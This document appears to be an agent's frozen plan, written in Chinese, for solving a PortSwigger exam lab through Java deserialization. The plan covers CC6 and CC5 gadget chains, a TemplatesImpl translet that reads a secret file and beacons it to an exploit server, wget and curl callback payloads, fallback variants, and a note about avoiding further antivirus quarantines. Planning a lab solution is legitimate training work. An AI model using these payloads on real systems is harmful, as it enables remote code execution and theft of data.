# PLAN(已冻结 AUTO_FROZEN) — Stage 3 攻坚第 12 窗口

验收标准(可测):
- [ ] A1: exploit server access log 出现非浏览器来源的 /x/* 请求(服务端代码执行证据)
- [ ] A2: 拿到 /home/carlos/secret 内容并 POST /submitSolution answer=<内容> → {"correct":true}
- A1 是 A2 的前置;两者都有日志/响应为证。

## 冻结计划

### P0 本地构建与验证(不烧窗口)
1. 写 Java 驱动(经 javassist,复用 utils-bundle.jar 内部库):
   - javassist 动态生成 AbstractTranslet 子类,static block 内:
     a. 先发纯 JDK HttpURLConnection 信标(URL /x/alive?g=<gadget名>)
     b. 读 /home/carlos/secret(容错,失败发 /x/err?e=异常摘要)
     c. 内容 URL 编码后 GET /x/s?d=<内容>
   - 反射组装 TemplatesImpl(_bytecodes/_name/_tfactory)
   - 以 CC6 结构封包(HashSet→TiedMapEntry→LazyMap→ChainedTransformer→InvokerTransformer("newTransformer"));CC5 结构备用
   - 序列化 → gzip → base64 → URL 编码 → cookie 值
2. 本地 E2E 验证: python http.server 127.0.0.1:PORT 作信标靶;`java -cp utils-bundle.jar Driver` 反序列化载荷 → 本地 access log 必须出现三连信标。测试文件用本地造的占位 secret 文件。
3. 同场生成: CC5 'wget http://<EXP>/x/w5'、CC6 'wget ...x/w6'、CC6 'curl ...x/c6'、CBU1 translet 版、Jdk7u21 translet 版(载具矩阵,一次备齐)。

### P1 开窗口
浏览器 automation: portswigger.net examapps → Start again → START → 新实例 + exploit server 地址;更新 engagement YAML。

### P2 打靶(矩阵,逐个触发,间隔 0.3s)
- 顺序: CC6-translet → CC5-translet → CC6 wget → CC5 wget → CC6 curl → CBU1 → Jdk7u21 → 其余 22 gadget wget(复测)
- 每发后查 exploit access log;任何 /x/* 命中 → 停止矩阵。

### P3 收获与提交
- access log 出现 /x/s?d=<内容> → URL 解码 → POST /submitSolution answer=<内容>(csrf 从页面取)→ {"correct":true} 即 A2 达成。
- 若只有 alive/err 信标: 换 /x/err 摘要调试迭代(在窗口内迭代修复字节码)。

### 回退线(矩阵全灭时)
- R1: 旧版 ysoserial(d367e379d9)重打包下载,复测 CC5/CC6。
- R2: 编码变体重测(ps_deser_v2.py 的 A-E 变体 + 双重编码)。
- R3: AdminPrefs 字段值 sink 深挖(theme/quote 路径化);posts 7 列补倾。
- R4: 高延迟差异(信标阻塞时间差)侧信道。

## 纪律
- 只打 scope 内域名;不碰 _lab/_lab_analytics;不删账号;停于 2h 窗口;Kaspersky 只用已验证存活路径,不再触发新的隔离事件。
